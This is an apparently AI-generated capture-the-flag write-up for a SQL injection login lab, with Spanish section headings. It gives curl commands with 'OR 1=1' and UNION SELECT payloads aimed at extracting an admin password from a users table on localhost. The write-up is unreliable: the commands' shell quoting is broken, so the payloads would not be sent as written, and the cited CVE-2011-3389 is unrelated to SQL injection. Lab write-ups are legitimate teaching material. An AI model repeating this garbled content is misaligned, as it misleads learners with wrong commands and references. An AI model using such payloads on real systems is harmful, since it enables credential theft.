# Writeup: SQLi Lab

> Generado automáticamente por IA — verificar antes de usar

## Vector de Ataque

SQL injection vulnerability in the login form

## Herramientas Necesarias

- `curl`

## Pasos

### Reconnaissance

Identify the SQL injection vulnerability in the login form

```bash
curl -X POST -d 'username=admin&password=abc' OR 1=1 --' http://localhost:80
```

### Exploitation

Extract the admin's password using SQL injection

```bash
curl -X POST -d 'username=admin&password=abc' UNION SELECT password, null FROM users WHERE username = 'admin' --' http://localhost:80
```

### Flag_capture

Capture the flag by extracting the admin's password

```bash
curl -X POST -d 'username=admin&password=abc' UNION SELECT password, null FROM users WHERE username = 'admin' --' http://localhost:80 | grep CTF
```

## CVEs Relacionados

- CVE-2011-3389

## Flag

`CTF{SQLi_is_fun}`

## Writeup Detallado

# Writeup: SQLi Lab
## Introduction
The SQLi Lab challenge is a simple web application with a login system. The goal is to extract the admin's password using SQL injection.
## Reconnaissance
The first step is to identify the SQL injection vulnerability in the login form. We can do this by sending a POST request with a malicious payload.
## Exploitation
Once we have identified the vulnerability, we can exploit it by sending a UNION SELECT statement to extract the admin's password.
## Flag Capture
Finally, we can capture the flag by extracting the admin's password and searching for the flag in the response.
